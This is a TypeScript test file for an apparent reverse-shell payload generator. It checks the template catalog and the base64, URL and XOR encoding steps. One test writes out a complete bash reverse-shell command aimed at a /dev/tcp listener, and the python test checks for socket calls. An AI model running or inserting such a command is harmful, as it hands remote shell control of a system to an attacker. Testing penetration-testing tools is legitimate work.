import { test } from 'node:test';
import assert from 'node:assert/strict';
import { getCatalog, getTemplateById, listCatalog, listCategories } from './index';
import { fill } from '../engine/fill';
import { runPipeline } from '../engine/pipeline';
import { validateTemplate } from '../engine/validate';
import type { Field, Template } from '../types';

// Build a sample value map for a template from its field schema.
function sampleValues(t: Template): Record<string, unknown> {
  const values: Record<string, unknown> = {};
  for (const f of t.fields) {
    values[f.name] = sampleValueFor(f);
  }
  return values;
}

function sampleValueFor(f: Field): unknown {
  switch (f.type) {
    case 'ip': return '10.10.10.5';
    case 'port': return 4444;
    case 'number': return 1;
    case 'boolean': return true;
    case 'select': return f.options[0] ?? '';
    case 'string':
    case 'textarea':
      return typeof f.default === 'string' ? f.default : 'sample';
    default: return '';
  }
}

test('catalog loads all revshell templates (>= 9)', () => {
  const cat = getCatalog();
  assert.ok(cat.length >= 9, `expected >= 9 templates, got ${cat.length}`);
  const ids = cat.map((t) => t.id);
  for (const expected of [
    'revshell.bash', 'revshell.python', 'revshell.php', 'revshell.perl',
    'revshell.ruby', 'revshell.powershell', 'revshell.java', 'revshell.node',
    'revshell.socat',
  ]) {
    assert.ok(ids.includes(expected), `missing template ${expected}`);
  }
});

test('listCategories includes revshell', () => {
  assert.ok(listCategories().includes('revshell'));
});

test('listCatalog returns summaries with id/category/name', () => {
  const summaries = listCatalog();
  assert.ok(summaries.length >= 9);
  for (const s of summaries) {
    assert.ok(s.id && s.category && s.name, `bad summary: ${JSON.stringify(s)}`);
  }
});

test('every template is schema-valid', () => {
  for (const t of getCatalog()) {
    const v = validateTemplate(t);
    assert.equal(v.ok, true, `${t.id}: ${v.errors.join('; ')}`);
  }
});

test('every template fills to non-empty output with no unresolved placeholders', () => {
  for (const t of getCatalog()) {
    const out = fill(t, sampleValues(t));
    assert.ok(out.length > 0, `${t.id} produced empty output`);
    assert.ok(!out.includes('{{'), `${t.id} has unresolved placeholder: ${out}`);
    assert.ok(!out.includes('}}'), `${t.id} has unresolved placeholder: ${out}`);
  }
});

test('every template survives a base64 pipeline step', () => {
  for (const t of getCatalog()) {
    const filled = fill(t, sampleValues(t));
    const b64 = runPipeline(filled, [{ encoder: 'base64' }]);
    assert.ok(b64.length > 0, `${t.id} base64 output empty`);
    // base64 of a non-empty string is non-empty and decodes back
    assert.ok(/^[A-Za-z0-9+/=]+$/.test(b64), `${t.id} base64 output not base64: ${b64}`);
  }
});

test('every template survives a multi-step pipeline (url -> base64 -> xor)', () => {
  for (const t of getCatalog()) {
    const filled = fill(t, sampleValues(t));
    const chained = runPipeline(filled, [
      { encoder: 'url' },
      { encoder: 'base64' },
      { encoder: 'xor', options: { key: 'k' } },
    ]);
    assert.ok(chained.length > 0, `${t.id} chained output empty`);
  }
});

test('bash template renders the canonical /dev/tcp payload', () => {
  const t = getTemplateById('revshell.bash');
  assert.ok(t, 'revshell.bash not found');
  const out = fill(t!, { lhost: '10.10.10.5', lport: 4444, shell: 'bash' });
  assert.equal(out, 'bash -i >& /dev/tcp/10.10.10.5/4444 0>&1');
});

test('python template interpolates lhost/lport', () => {
  const t = getTemplateById('revshell.python');
  assert.ok(t);
  const out = fill(t!, { lhost: '10.10.10.5', lport: 4444 });
  assert.ok(out.includes('10.10.10.5'), 'python output missing lhost');
  assert.ok(out.includes('4444'), 'python output missing lport');
  assert.ok(out.includes('socket'), 'python output missing socket call');
});
